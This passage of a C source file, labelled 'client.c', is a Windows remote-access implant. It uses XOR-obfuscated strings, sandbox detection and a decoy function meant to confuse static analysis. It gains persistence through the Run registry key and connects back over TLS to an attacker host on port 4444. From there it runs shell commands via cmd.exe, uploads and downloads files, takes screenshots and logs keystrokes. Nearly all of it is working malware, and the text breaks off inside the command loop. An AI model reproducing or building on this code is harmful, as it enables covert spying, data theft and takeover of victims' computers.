// Provided client.c 
#define SECURITY_WIN32
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <objidl.h>
#include <gdiplus.h>
#include <ws2tcpip.h>
#include <sspi.h>
#include <schannel.h>
#include <stdio.h>
#include <stdlib.h>
#include <time.h>
#include <gdiplus.h>

// Forward declarations
int tls_send(SOCKET sock, CtxtHandle *hCtxt, const char *data, int len);
int tls_recv(SOCKET sock, CtxtHandle *hCtxt, char *buffer, int size);

#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "secur32.lib")
#pragma comment(lib, "gdi32.lib")
#pragma comment(lib, "gdiplus.lib")

#define ENCRYPTED_IP "Your_Encrypted_Public_IP_Adress"                                                                                                                                   // XOR-encrypted "196.203.226.33"
#define ENCRYPTED_REG_PATH "\x1E\x16\x35\x11\x14\x13\x17\x11\x17\x28\x10\x52\x40\x5C\x3E\x16\x35\x11\x3F\x25\x0C\x1A\x2F\x0A\x0E\x42\x6E\x70\x38\x0B\x21\x00\x0D\x06\x33\x11\x39\x16\x10\x5E\x5C\x6F\x1F\x0C\x3D" // XOR-encrypted "Software\\Microsoft\\Windows\\CurrentVersion\\Run"
#define ENCRYPTED_SHELL_NAME "\x1F\x1C\x25\x00\x11\x01\x00\x27\x23\x00\x15\x5D"                                                                                                                                   // XOR-encrypted "ReverseShell"
#define ENCRYPTED_CMD "\x2E\x14\x37\x4B\x06\x0A\x00"                                                                                                                                                              // XOR-encrypted "cmd.exe"
#define ATTACKER_PORT 4444
#define BUFFER_SIZE 4096
#define XOR_KEY "MySecretKey123"
#define MIN_RECONNECT_DELAY 4000 // 4 seconds
#define MAX_RECONNECT_DELAY 6000 // 6 seconds
#define MAX_HISTORY 100 // Maximum number of commands to store
#define KEYLOG_FILE "keylog.txt"

// Function pointers for Winsock APIs
typedef int(WINAPI *pWSAStartup)(WORD, LPWSADATA);
typedef SOCKET(WINAPI *pSocket)(int, int, int);
typedef int(WINAPI *pConnect)(SOCKET, const struct sockaddr *, int);
typedef int(WINAPI *pClosesocket)(SOCKET);
typedef int(WINAPI *pWSACleanup)(void);
typedef int(WINAPI *pInetPton)(int, PCSTR, PVOID);

// Function pointers for Schannel APIs
typedef SECURITY_STATUS(WINAPI *pAcquireCredentialsHandleA)(LPSTR, LPSTR, ULONG, PVOID, PVOID, SEC_GET_KEY_FN, PVOID, PCredHandle, PTimeStamp);
typedef SECURITY_STATUS(WINAPI *pInitializeSecurityContextA)(PCredHandle, PCtxtHandle, LPSTR, ULONG, ULONG, ULONG, PSecBufferDesc, ULONG, PCtxtHandle, PSecBufferDesc, PULONG, PTimeStamp);
typedef SECURITY_STATUS(WINAPI *pEncryptMessage)(PCtxtHandle, ULONG, PSecBufferDesc, ULONG);
typedef SECURITY_STATUS(WINAPI *pDecryptMessage)(PCtxtHandle, PSecBufferDesc, ULONG, PULONG);
typedef SECURITY_STATUS(WINAPI *pFreeContextBuffer)(PVOID);
typedef SECURITY_STATUS(WINAPI *pDeleteSecurityContext)(PCtxtHandle);
typedef SECURITY_STATUS(WINAPI *pFreeCredentialsHandle)(PCredHandle);

// Command history structure
typedef struct {
    char *commands[MAX_HISTORY];
    int count;
} CommandHistory;

CommandHistory cmd_history = {0};

// XOR decryption function
void xor_decrypt(const char *data, int len, char *output)
{
    for (int i = 0; i < len; i++)
    {
        output[i] = data[i] ^ XOR_KEY[i % strlen(XOR_KEY)];
    }
    output[len] = '\0';
    printf("[DEBUG] Decrypted data: %s\n", output);
}

// Dummy function to confuse static analysis
void dummy_function()
{
    int x = rand() % 100;
    printf("[DEBUG] Dummy function running with random value: %d\n", x);
    for (int i = 0; i < x; i++)
    {
        Sleep(10);
    }
}

// Basic sandbox detection
int is_sandbox()
{
    SYSTEMTIME st;
    GetSystemTime(&st);
    printf("[DEBUG] System year: %d\n", st.wYear);
    if (st.wYear < 2020)
    {
        printf("[DEBUG] Sandbox detected: System time is too old\n");
        return 1;
    }
    MEMORYSTATUSEX memInfo = {sizeof(MEMORYSTATUSEX)};
    if (!GlobalMemoryStatusEx(&memInfo))
    {
        printf("[DEBUG] GlobalMemoryStatusEx failed: %lu\n", GetLastError());
        return 1;
    }
    printf("[DEBUG] Total physical memory: %llu MB\n", memInfo.ullTotalPhys / (1024 * 1024));
    if (memInfo.ullTotalPhys < 1024ULL * 1024 * 512)
    {
        printf("[DEBUG] Sandbox detected: Insufficient memory\n");
        return 1;
    }
    return 0;
}

// Obfuscated API name resolution
FARPROC get_api(HMODULE module, const char *api_name)
{
    printf("[DEBUG] Resolving API: %s\n", api_name);
    FARPROC result = GetProcAddress(module, api_name);
    printf("[DEBUG] API %s address: %p\n", api_name, result);
    return result;
}

void add_to_startup()
{
    dummy_function();
    char reg_path[64], shell_name[16], path[MAX_PATH];
    xor_decrypt(ENCRYPTED_REG_PATH, sizeof(ENCRYPTED_REG_PATH) - 1, reg_path);
    xor_decrypt(ENCRYPTED_SHELL_NAME, sizeof(ENCRYPTED_SHELL_NAME) - 1, shell_name);

    if (GetModuleFileNameA(NULL, path, MAX_PATH) == 0)
    {
        printf("[DEBUG] Failed to get module file name: %lu\n", GetLastError());
        return;
    }
    printf("[DEBUG] Module file path: %s\n", path);

    HKEY hKey;
    LONG result = RegOpenKeyExA(HKEY_CURRENT_USER, reg_path, 0, KEY_SET_VALUE, &hKey);
    if (result == ERROR_SUCCESS)
    {
        printf("[DEBUG] Registry key opened successfully: %s\n", reg_path);
        result = RegSetValueExA(hKey, shell_name, 0, REG_SZ, (const BYTE *)path, (DWORD)(strlen(path) + 1));
        printf("[DEBUG] Registry value set: %s = %s, result: %ld\n", shell_name, path, result);
        RegCloseKey(hKey);
    }
    else
    {
        printf("[DEBUG] Failed to open registry key %s: %ld (try running as administrator if error is 5)\n", reg_path, result);
    }
}

// Check for admin privileges
BOOL is_admin()
{
    BOOL isElevated = FALSE;
    HANDLE hToken = NULL;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken))
    {
        TOKEN_ELEVATION elevation;
        DWORD dwSize;
        if (GetTokenInformation(hToken, TokenElevation, &elevation, sizeof(elevation), &dwSize))
        {
            isElevated = elevation.TokenIsElevated;
        }
        CloseHandle(hToken);
    }
    printf("[DEBUG] Admin privilege check: %s\n", isElevated ? "Elevated" : "Not elevated");
    return isElevated;
}

// Initialize GDI+ for screenshot
ULONG_PTR init_gdiplus()
{
    GdiplusStartupInput gdiplusStartupInput;
    ULONG_PTR gdiplusToken;
    gdiplusStartupInput.GdiplusVersion = 1;
    GdiplusStartup(&gdiplusToken, &gdiplusStartupInput, NULL);
    return gdiplusToken;
}

int capture_screenshot(char *output, int output_size)
{
    HDC hScreenDC = GetDC(NULL);
    HDC hMemoryDC = CreateCompatibleDC(hScreenDC);
    int width = GetSystemMetrics(SM_CXSCREEN);
    int height = GetSystemMetrics(SM_CYSCREEN);
    HBITMAP hBitmap = CreateCompatibleBitmap(hScreenDC, width, height);
    SelectObject(hMemoryDC, hBitmap);
    BitBlt(hMemoryDC, 0, 0, width, height, hScreenDC, 0, 0, SRCCOPY);

    ULONG_PTR gdiplusToken = init_gdiplus();
    GpBitmap *gpBitmap;
    GdipCreateBitmapFromHBITMAP(hBitmap, NULL, &gpBitmap);

    IStream *stream = NULL;
    CreateStreamOnHGlobal(NULL, TRUE, &stream);
    CLSID clsidBMP;
    CLSIDFromString(L"{557cf400-1a04-11d3-9a73-0000f81ef32e}", &clsidBMP);
    GdipSaveImageToStream(gpBitmap, stream, &clsidBMP, NULL);

    HGLOBAL hGlobal;
    GetHGlobalFromStream(stream, &hGlobal);
    SIZE_T size = GlobalSize(hGlobal);
    if (size > output_size - 1)
        size = output_size - 1;

    void *pData = GlobalLock(hGlobal);
    memcpy(output, pData, size);
    GlobalUnlock(hGlobal);

    GdipDisposeImage(gpBitmap);
    if (stream) {
        stream->lpVtbl->Release(stream);
    }
    DeleteObject(hBitmap);
    DeleteDC(hMemoryDC);
    ReleaseDC(NULL, hScreenDC);
    GdiplusShutdown(gdiplusToken);

    printf("[DEBUG] Screenshot captured, size: %zu bytes\n", size);
    return (int)size;
}
// File upload/download
int upload_file(const char *filename, SOCKET sock, CtxtHandle *hCtxt)
{
    HANDLE hFile = CreateFileA(filename, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE)
    {
        printf("[DEBUG] Failed to open file %s: %lu\n", filename, GetLastError());
        return 0;
    }

    DWORD fileSize = GetFileSize(hFile, NULL);
    char *buffer = (char *)malloc(fileSize);
    if (!buffer)
    {
        CloseHandle(hFile);
        return 0;
    }

    DWORD bytesRead;
    if (!ReadFile(hFile, buffer, fileSize, &bytesRead, NULL))
    {
        printf("[DEBUG] Failed to read file %s: %lu\n", filename, GetLastError());
        free(buffer);
        CloseHandle(hFile);
        return 0;
    }

    int sent = tls_send(sock, hCtxt, buffer, bytesRead);
    free(buffer);
    CloseHandle(hFile);
    printf("[DEBUG] Uploaded file %s, size: %lu bytes\n", filename, bytesRead);
    return sent > 0;
}

int download_file(const char *filename, SOCKET sock, CtxtHandle *hCtxt)
{
    char buffer[BUFFER_SIZE];
    int totalReceived = 0;

    HANDLE hFile = CreateFileA(filename, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE)
    {
        printf("[DEBUG] Failed to create file %s: %lu\n", filename, GetLastError());
        return 0;
    }

    while (1)
    {
        int received = tls_recv(sock, hCtxt, buffer, BUFFER_SIZE - 1);
        if (received <= 0)
            break;
        buffer[received] = '\0';
        if (strstr(buffer, "\nEND_OF_FILE"))
            break;

        DWORD bytesWritten;
        WriteFile(hFile, buffer, received, &bytesWritten, NULL);
        totalReceived += bytesWritten;
    }

    CloseHandle(hFile);
    printf("[DEBUG] Downloaded file %s, size: %d bytes\n", filename, totalReceived);
    return totalReceived > 0;
}

// Keylogging
void keylog(char *output, int output_size)
{
    char buffer[256] = {0};
    int pos = 0;

    for (int key = 8; key <= 255; key++)
    {
        if (GetAsyncKeyState(key) & 0x0001)
        {
            if (key >= ' ' && key <= '~')
                pos += snprintf(buffer + pos, sizeof(buffer) - pos - 1, "%c", key);
            else if (key == VK_RETURN)
                pos += snprintf(buffer + pos, sizeof(buffer) - pos - 1, "[ENTER]");
            else if (key == VK_SPACE)
                pos += snprintf(buffer + pos, sizeof(buffer) - pos - 1, " ");
            else if (key == VK_BACK)
                pos += snprintf(buffer + pos, sizeof(buffer) - pos - 1, "[BACKSPACE]");
        }
    }

    if (pos > 0)
    {
        HANDLE hFile = CreateFileA(KEYLOG_FILE, FILE_APPEND_DATA, 0, NULL, OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if (hFile != INVALID_HANDLE_VALUE)
        {
            DWORD bytesWritten;
            WriteFile(hFile, buffer, pos, &bytesWritten, NULL);
            CloseHandle(hFile);
        }
        snprintf(output, output_size, "Keylog appended: %s\n", buffer);
    }
    else
    {
        snprintf(output, output_size, "No keys pressed\n");
    }
}

// Command history management
void add_command_to_history(const char *cmd)
{
    if (cmd_history.count < MAX_HISTORY)
    {
        cmd_history.commands[cmd_history.count] = _strdup(cmd);
        if (cmd_history.commands[cmd_history.count])
            cmd_history.count++;
    }
    else
    {
        free(cmd_history.commands[0]);
        for (int i = 1; i < MAX_HISTORY; i++)
            cmd_history.commands[i - 1] = cmd_history.commands[i];
        cmd_history.commands[MAX_HISTORY - 1] = _strdup(cmd);
    }
}

void get_command_history(char *output, int output_size)
{
    int pos = 0;
    pos += snprintf(output, output_size, "Command History:\n");
    for (int i = 0; i < cmd_history.count && pos < output_size - 1; i++)
    {
        pos += snprintf(output + pos, output_size - pos, "%d: %s\n", i + 1, cmd_history.commands[i]);
    }
}

// Initialize TLS context
SECURITY_STATUS initialize_tls(SOCKET sock, CredHandle *hCred, CtxtHandle *hCtxt, char *server_name)
{
    HMODULE secur32 = LoadLibraryA("secur32.dll");
    if (!secur32)
    {
        printf("[DEBUG] Failed to load secur32.dll: %lu\n", GetLastError());
        return SEC_E_INTERNAL_ERROR;
    }

    pAcquireCredentialsHandleA AcquireCredentialsHandleA = (pAcquireCredentialsHandleA)get_api(secur32, "AcquireCredentialsHandleA");
    pInitializeSecurityContextA InitializeSecurityContextA = (pInitializeSecurityContextA)get_api(secur32, "InitializeSecurityContextA");
    if (!AcquireCredentialsHandleA || !InitializeSecurityContextA)
    {
        printf("[DEBUG] Failed to resolve Schannel APIs\n");
        FreeLibrary(secur32);
        return SEC_E_INTERNAL_ERROR;
    }

    SCHANNEL_CRED schannelCred = {0};
    schannelCred.dwVersion = SCHANNEL_CRED_VERSION;
    schannelCred.dwFlags = SCH_CRED_NO_DEFAULT_CREDS | SCH_CRED_MANUAL_CRED_VALIDATION;

    TimeStamp tsExpiry;
    SECURITY_STATUS status = AcquireCredentialsHandleA(NULL, UNISP_NAME_A, SECPKG_CRED_OUTBOUND, NULL, &schannelCred, NULL, NULL, hCred, &tsExpiry);
    if (status != SEC_E_OK)
    {
        printf("[DEBUG] AcquireCredentialsHandleA failed: 0x%08X\n", status);
        FreeLibrary(secur32);
        return status;
    }
    printf("[DEBUG] TLS credentials acquired\n");

    SecBufferDesc outBuffer = {0};
    SecBuffer outBuffers[2] = {{0, SECBUFFER_TOKEN, NULL}, {0, SECBUFFER_EMPTY, NULL}};
    outBuffer.cBuffers = 2;
    outBuffer.pBuffers = outBuffers;
    outBuffer.ulVersion = SECBUFFER_VERSION;

    SecBufferDesc inBuffer = {0};
    SecBuffer inBuffers[2] = {{0, SECBUFFER_TOKEN, NULL}, {0, SECBUFFER_EMPTY, NULL}};
    inBuffer.cBuffers = 2;
    inBuffer.pBuffers = inBuffers;
    inBuffer.ulVersion = SECBUFFER_VERSION;

    char buffer[BUFFER_SIZE];
    DWORD contextFlags = ISC_REQ_SEQUENCE_DETECT | ISC_REQ_REPLAY_DETECT | ISC_REQ_CONFIDENTIALITY | ISC_REQ_ALLOCATE_MEMORY;
    ULONG contextAttributes;
    status = InitializeSecurityContextA(hCred, NULL, server_name, contextFlags, 0, 0, NULL, 0, hCtxt, &outBuffer, &contextAttributes, &tsExpiry);
    if (status != SEC_I_CONTINUE_NEEDED)
    {
        printf("[DEBUG] InitializeSecurityContextA (initial) failed: 0x%08X\n", status);
        FreeLibrary(secur32);
        return status;
    }
    printf("[DEBUG] TLS initial context initialized\n");

    int totalSent, totalRecv;
    while (status == SEC_I_CONTINUE_NEEDED || status == SEC_E_OK)
    {
        if (outBuffers[0].cbBuffer > 0 && outBuffers[0].pvBuffer)
        {
            totalSent = 0;
            while (totalSent < outBuffers[0].cbBuffer)
            {
                int sent = send(sock, (char *)outBuffers[0].pvBuffer + totalSent, outBuffers[0].cbBuffer - totalSent, 0);
                if (sent == SOCKET_ERROR)
                {
                    printf("[DEBUG] TLS handshake send failed: %d\n", WSAGetLastError());
                    FreeContextBuffer(outBuffers[0].pvBuffer);
                    FreeLibrary(secur32);
                    return SEC_E_INTERNAL_ERROR;
                }
                totalSent += sent;
                printf("[DEBUG] TLS handshake sent %d/%d bytes\n", totalSent, outBuffers[0].cbBuffer);
            }
            FreeContextBuffer(outBuffers[0].pvBuffer);
            outBuffers[0].pvBuffer = NULL;
            outBuffers[0].cbBuffer = 0;
        }

        if (status == SEC_E_OK)
            break;

        totalRecv = 0;
        inBuffers[0].pvBuffer = buffer;
        inBuffers[0].cbBuffer = BUFFER_SIZE;
        inBuffers[0].BufferType = SECBUFFER_TOKEN;

        int received = recv(sock, buffer, BUFFER_SIZE, 0);
        if (received <= 0)
        {
            printf("[DEBUG] TLS handshake recv failed: %d\n", WSAGetLastError());
            FreeLibrary(secur32);
            return SEC_E_INTERNAL_ERROR;
        }
        totalRecv = received;
        printf("[DEBUG] TLS handshake received %d bytes\n", totalRecv);

        inBuffer.cBuffers = 1;
        status = InitializeSecurityContextA(hCred, hCtxt, NULL, contextFlags, 0, 0, &inBuffer, 0, NULL, &outBuffer, &contextAttributes, &tsExpiry);
        if (status != SEC_E_OK && status != SEC_I_CONTINUE_NEEDED)
        {
            printf("[DEBUG] InitializeSecurityContextA (loop) failed: 0x%08X\n", status);
            FreeLibrary(secur32);
            return status;
        }
    }
    printf("[DEBUG] TLS handshake completed\n");
    FreeLibrary(secur32);
    return SEC_E_OK;
}

// Send encrypted data
int tls_send(SOCKET sock, CtxtHandle *hCtxt, const char *data, int len)
{
    HMODULE secur32 = LoadLibraryA("secur32.dll");
    pEncryptMessage EncryptMessage = (pEncryptMessage)get_api(secur32, "EncryptMessage");
    if (!EncryptMessage)
    {
        printf("[DEBUG] Failed to resolve EncryptMessage\n");
        FreeLibrary(secur32);
        return SOCKET_ERROR;
    }

    SecPkgContext_StreamSizes sizes;
    SECURITY_STATUS status = QueryContextAttributesA(hCtxt, SECPKG_ATTR_STREAM_SIZES, &sizes);
    if (status != SEC_E_OK)
    {
        printf("[DEBUG] QueryContextAttributesA failed: 0x%08X\n", status);
        FreeLibrary(secur32);
        return SOCKET_ERROR;
    }
    printf("[DEBUG] TLS stream sizes: Header=%lu, Message=%lu, Trailer=%lu\n", sizes.cbHeader, sizes.cbMaximumMessage, sizes.cbTrailer);

    char *buffer = (char *)malloc(sizes.cbHeader + len + sizes.cbTrailer);
    if (!buffer)
    {
        printf("[DEBUG] TLS send buffer allocation failed\n");
        FreeLibrary(secur32);
        return SOCKET_ERROR;
    }

    memcpy(buffer + sizes.cbHeader, data, len);

    SecBufferDesc message = {0};
    SecBuffer buffers[3] = {
        {sizes.cbHeader, SECBUFFER_STREAM_HEADER, buffer},
        {len, SECBUFFER_DATA, buffer + sizes.cbHeader},
        {sizes.cbTrailer, SECBUFFER_STREAM_TRAILER, buffer + sizes.cbHeader + len}};
    message.cBuffers = 3;
    message.pBuffers = buffers;
    message.ulVersion = SECBUFFER_VERSION;

    status = EncryptMessage(hCtxt, 0, &message, 0);
    if (status != SEC_E_OK)
    {
        printf("[DEBUG] EncryptMessage failed: 0x%08X\n", status);
        free(buffer);
        FreeLibrary(secur32);
        return SOCKET_ERROR;
    }
    printf("[DEBUG] TLS data encrypted, total size: %lu\n", sizes.cbHeader + len + sizes.cbTrailer);

    int totalSent = 0;
    while (totalSent < sizes.cbHeader + len + sizes.cbTrailer)
    {
        int sent = send(sock, buffer + totalSent, sizes.cbHeader + len + sizes.cbTrailer - totalSent, 0);
        if (sent == SOCKET_ERROR)
        {
            printf("[DEBUG] TLS send failed: %d\n", WSAGetLastError());
            free(buffer);
            FreeLibrary(secur32);
            return SOCKET_ERROR;
        }
        totalSent += sent;
        printf("[DEBUG] TLS sent %d/%lu bytes\n", totalSent, sizes.cbHeader + len + sizes.cbTrailer);
    }

    free(buffer);
    FreeLibrary(secur32);
    return totalSent;
}

// Receive and decrypt data
int tls_recv(SOCKET sock, CtxtHandle *hCtxt, char *buffer, int size)
{
    HMODULE secur32 = LoadLibraryA("secur32.dll");
    pDecryptMessage DecryptMessage = (pDecryptMessage)get_api(secur32, "DecryptMessage");
    if (!DecryptMessage)
    {
        printf("[DEBUG] Failed to resolve DecryptMessage\n");
        FreeLibrary(secur32);
        return SOCKET_ERROR;
    }

    SecPkgContext_StreamSizes sizes;
    SECURITY_STATUS status = QueryContextAttributesA(hCtxt, SECPKG_ATTR_STREAM_SIZES, &sizes);
    if (status != SEC_E_OK)
    {
        printf("[DEBUG] QueryContextAttributesA failed: 0x%08X\n", status);
        FreeLibrary(secur32);
        return SOCKET_ERROR;
    }

    char *recvBuffer = (char *)malloc(BUFFER_SIZE);
    if (!recvBuffer)
    {
        printf("[DEBUG] TLS recv buffer allocation failed\n");
        FreeLibrary(secur32);
        return SOCKET_ERROR;
    }

    int totalReceived = 0;
    int decryptedLen = 0;

    while (totalReceived < sizes.cbHeader + sizes.cbTrailer + 1)
    {
        int received = recv(sock, recvBuffer + totalReceived, BUFFER_SIZE - totalReceived, 0);
        if (received <= 0)
        {
            printf("[DEBUG] TLS recv failed: %d\n", WSAGetLastError());
            free(recvBuffer);
            FreeLibrary(secur32);
            return SOCKET_ERROR;
        }
        totalReceived += received;
        printf("[DEBUG] TLS received %d bytes\n", received);
    }

    SecBufferDesc message = {0};
    SecBuffer buffers[4] = {
        {totalReceived, SECBUFFER_DATA, recvBuffer},
        {0, SECBUFFER_EMPTY, NULL},
        {0, SECBUFFER_EMPTY, NULL},
        {0, SECBUFFER_EMPTY, NULL}};
    message.cBuffers = 4;
    message.pBuffers = buffers;
    message.ulVersion = SECBUFFER_VERSION;

    status = DecryptMessage(hCtxt, &message, 0, NULL);
    if (status != SEC_E_OK)
    {
        printf("[DEBUG] DecryptMessage failed: 0x%08X\n", status);
        free(recvBuffer);
        FreeLibrary(secur32);
        return SOCKET_ERROR;
    }

    for (int i = 0; i < 4; i++)
    {
        if (buffers[i].BufferType == SECBUFFER_DATA && buffers[i].cbBuffer > 0)
        {
            decryptedLen = buffers[i].cbBuffer;
            if (decryptedLen > size - 1)
                decryptedLen = size - 1;
            memcpy(buffer, buffers[i].pvBuffer, decryptedLen);
            buffer[decryptedLen] = '\0';
            printf("[DEBUG] TLS decrypted %d bytes: %s\n", decryptedLen, buffer);
            break;
        }
    }

    free(recvBuffer);
    FreeLibrary(secur32);
    return decryptedLen;
}

int execute_command(char *cmd, char *output, int output_size)
{
    HANDLE hReadPipe, hWritePipe;
    SECURITY_ATTRIBUTES sa = {sizeof(SECURITY_ATTRIBUTES), NULL, TRUE};
    STARTUPINFOA si = {sizeof(STARTUPINFOA)};
    PROCESS_INFORMATION pi = {0};
    char full_cmd[BUFFER_SIZE], cmd_exe[8];
    DWORD bytesRead;
    int success = 0;

    xor_decrypt(ENCRYPTED_CMD, sizeof(ENCRYPTED_CMD) - 1, cmd_exe);

    if (!CreatePipe(&hReadPipe, &hWritePipe, &sa, 0))
    {
        return 0;
    }

    si.dwFlags = STARTF_USESTDHANDLES;
    si.hStdOutput = hWritePipe;
    si.hStdError = hWritePipe;

    snprintf(full_cmd, sizeof(full_cmd), "%s /c %s", cmd_exe, cmd);

    if (CreateProcessA(NULL, full_cmd, NULL, NULL, TRUE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi))
    {
        CloseHandle(hWritePipe);
        WaitForSingleObject(pi.hProcess, INFINITE);

        DWORD totalBytesAvail;
        if (PeekNamedPipe(hReadPipe, NULL, 0, NULL, &totalBytesAvail, NULL) && totalBytesAvail > 0)
        {
            if (totalBytesAvail > output_size - 1)
                totalBytesAvail = output_size - 1;
            success = ReadFile(hReadPipe, output, totalBytesAvail, &bytesRead, NULL);
            output[bytesRead] = '\0';
        }
        else
        {
            strcpy(output, "Command executed with no output\n");
            success = 1;
        }

        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
    else
    {
        strcpy(output, "Error executing command\n");
    }

    CloseHandle(hReadPipe);
    return success;
}

int main()
{
    printf("[DEBUG] Starting main function\n");
    if (is_sandbox())
    {
        printf("[DEBUG] Exiting due to sandbox detection\n");
        return 0;
    }

    srand((unsigned int)time(NULL));
    printf("[DEBUG] Random seed initialized\n");

    const char *enc_WSAStartup = "WSAStartup";
    const char *enc_socket = "socket";
    const char *enc_connect = "connect";
    const char *enc_closesocket = "closesocket";
    const char *enc_WSACleanup = "WSACleanup";
    const char *enc_inet_pton = "inet_pton";

    printf("[DEBUG] Loading ws2_32.dll\n");
    HMODULE ws2_32 = LoadLibraryA("ws2_32.dll");
    if (!ws2_32)
    {
        printf("[DEBUG] Failed to load ws2_32.dll: %lu\n", GetLastError());
        return 1;
    }

    pWSAStartup WSAStartup = (pWSAStartup)get_api(ws2_32, enc_WSAStartup);
    pSocket socket = (pSocket)get_api(ws2_32, enc_socket);
    pConnect connect = (pConnect)get_api(ws2_32, enc_connect);
    pClosesocket closesocket = (pClosesocket)get_api(ws2_32, enc_closesocket);
    pWSACleanup WSACleanup = (pWSACleanup)get_api(ws2_32, enc_WSACleanup);
    pInetPton inet_pton = (pInetPton)get_api(ws2_32, enc_inet_pton);

    if (!WSAStartup || !socket || !connect || !closesocket || !WSACleanup || !inet_pton)
    {
        printf("[DEBUG] Failed to resolve one or more APIs\n");
        FreeLibrary(ws2_32);
        return 1;
    }
    printf("[DEBUG] All APIs resolved successfully\n");

    WSADATA wsaData;
    SOCKET sock = INVALID_SOCKET;
    struct sockaddr_in server;
    char recvbuf[BUFFER_SIZE];
    char output[BUFFER_SIZE];
    char decrypted_ip[16];
    CredHandle hCred;
    CtxtHandle hCtxt;
    int tls_initialized = 0;

    printf("[DEBUG] Adding to startup\n");
    add_to_startup();

    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0)
    {
        printf("[DEBUG] WSAStartup failed: %d\n", WSAGetLastError());
        FreeLibrary(ws2_32);
        return 1;
    }
    printf("[DEBUG] WSAStartup completed\n");

    while (1)
    {
        dummy_function();
        xor_decrypt(ENCRYPTED_IP, sizeof(ENCRYPTED_IP) - 1, decrypted_ip);

        printf("[DEBUG] Creating socket\n");
        sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
        if (sock == INVALID_SOCKET)
        {
            printf("[DEBUG] Socket creation failed: %d\n", WSAGetLastError());
            WSACleanup();
            Sleep(MIN_RECONNECT_DELAY + (rand() % (MAX_RECONNECT_DELAY - MIN_RECONNECT_DELAY)));
            continue;
        }
        printf("[DEBUG] Socket created: %llu\n", (unsigned long long)sock);

        server.sin_family = AF_INET;
        server.sin_port = htons(ATTACKER_PORT);
        if (inet_pton(AF_INET, decrypted_ip, &server.sin_addr) != 1)
        {
            printf("[DEBUG] Invalid IP address: %s\n", decrypted_ip);
            closesocket(sock);
            Sleep(MIN_RECONNECT_DELAY + (rand() % (MAX_RECONNECT_DELAY - MIN_RECONNECT_DELAY)));
            continue;
        }
        printf("[DEBUG] Server address configured: %s:%d\n", decrypted_ip, ATTACKER_PORT);

        printf("[DEBUG] Attempting to connect to %s:%d\n", decrypted_ip, ATTACKER_PORT);
        if (connect(sock, (struct sockaddr *)&server, sizeof(server)) == SOCKET_ERROR)
        {
            printf("[DEBUG] connect() failed: %d (check if server is running at %s:%d)\n",
                   WSAGetLastError(), decrypted_ip, ATTACKER_PORT);
            closesocket(sock);
            Sleep(MIN_RECONNECT_DELAY + (rand() % (MAX_RECONNECT_DELAY - MIN_RECONNECT_DELAY)));
            continue;
        }
        printf("[DEBUG] Connected to server\n");

        // Initialize TLS
        SECURITY_STATUS status = initialize_tls(sock, &hCred, &hCtxt, decrypted_ip);
        if (status != SEC_E_OK)
        {
            printf("[DEBUG] TLS initialization failed: 0x%08X\n", status);
            closesocket(sock);
            Sleep(MIN_RECONNECT_DELAY + (rand() % (MAX_RECONNECT_DELAY - MIN_RECONNECT_DELAY)));
            continue;
        }
        tls_initialized = 1;
        printf("[DEBUG] TLS connection established\n");

        while (tls_initialized)
        {
            // Clear receive buffer before each command
            memset(recvbuf, 0, sizeof(recvbuf));
            
            int recv_len = tls_recv(sock, &hCtxt, recvbuf, BUFFER_SIZE - 1);
            if (recv_len <= 0)
            {
                printf("[DEBUG] tls_recv failed or connection closed\n");
                break;
            }

            // Properly null-terminate received command
            recvbuf[recv_len] = '\0';
            printf("[DEBUG] Received command: %s\n", recvbuf);

            // Add command to history
            add_command_to_history(recvbuf);

            // Clear output buffer for each command
            memset(output, 0, BUFFER_SIZE);

            if (strcmp(recvbuf, "exit") == 0)
            {
                printf("[DEBUG] Exit command received\n");
                break;
            }
            else if (strncmp(recvbuf, "upload ", 7) == 0)
            {
                char *filename = recvbuf + 7;
                if (upload_file(filename, sock, &hCtxt))
                    snprintf(output, BUFFER_SIZE - 20, "File %s uploaded successfully\n", filename);
                else
                    snprintf(output, BUFFER_SIZE - 20, "Failed to upload file %s\n", filename);
            }
            else if (strncmp(recvbuf, "download ", 9) == 0)
            {
                char *filename = recvbuf + 9;
                if (download_file(filename, sock, &hCtxt))
                    snprintf(output, BUFFER_SIZE - 20, "File %s downloaded successfully\n", filename);
                else
                    snprintf(output, BUFFER_SIZE - 20, "Failed to download file %s\n", filename);
            }
            else if (strcmp(recvbuf, "screenshot") == 0)
            {
                int size = capture_screenshot(output, BUFFER_SIZE - 20);
                if (size > 0)
                {
                    if (tls_send(sock, &hCtxt, output, size) == SOCKET_ERROR)
                    {
                        printf("[DEBUG] tls_send failed for screenshot\n");
                        break;
                    }
                    snprintf(output, BUFFER_SIZE - 20, "Screenshot sent successfully\n");
                }
                else
                {
                    snprintf(output, BUFFER_SIZE - 20, "Failed to capture screenshot\n");
                }
            }
            else if (strcmp(recvbuf, "keylog") == 0)
            {
                keylog(output, BUFFER_SIZE - 20);
            }
            else if (strcmp(recvbuf, "is_admin") == 0)
            {
                snprintf(output, BUFFER_SIZE - 20, "Admin status: %s\n", is_admin() ? "Elevated" : "Not elevated");
            }
            else if (strcmp(recvbuf, "history") == 0)
            {
                get_command_history(output, BUFFER_SIZE - 20);
            }
            else
            {
                // Execute command first BEFORE adding marker
                int success = execute_command(recvbuf, output, BUFFER_SIZE - 20);

                if (success)
                {
                    // Append marker AFTER getting command output
                    strcat(output, "\nEND_OF_OUTPUT");
                    
                    if (tls_send(sock, &hCtxt, output, (int)strlen(output)) == SOCKET_ERROR)
                    {
                        printf("[DEBUG] tls_send failed\n");
                        break;
                    }
                }
                else
                {
                    const char *err_msg = "Failed to execute command\n";
                    // Use separate buffer for error to avoid corruption
                    char error_buf[BUFFER_SIZE];
                    strcpy(error_buf, err_msg);
                    strcat(error_buf, "\nEND_OF_OUTPUT");
                    tls_send(sock, &hCtxt, error_buf, (int)strlen(error_buf));
                }
                continue; // Skip sending output again for regular commands
            }

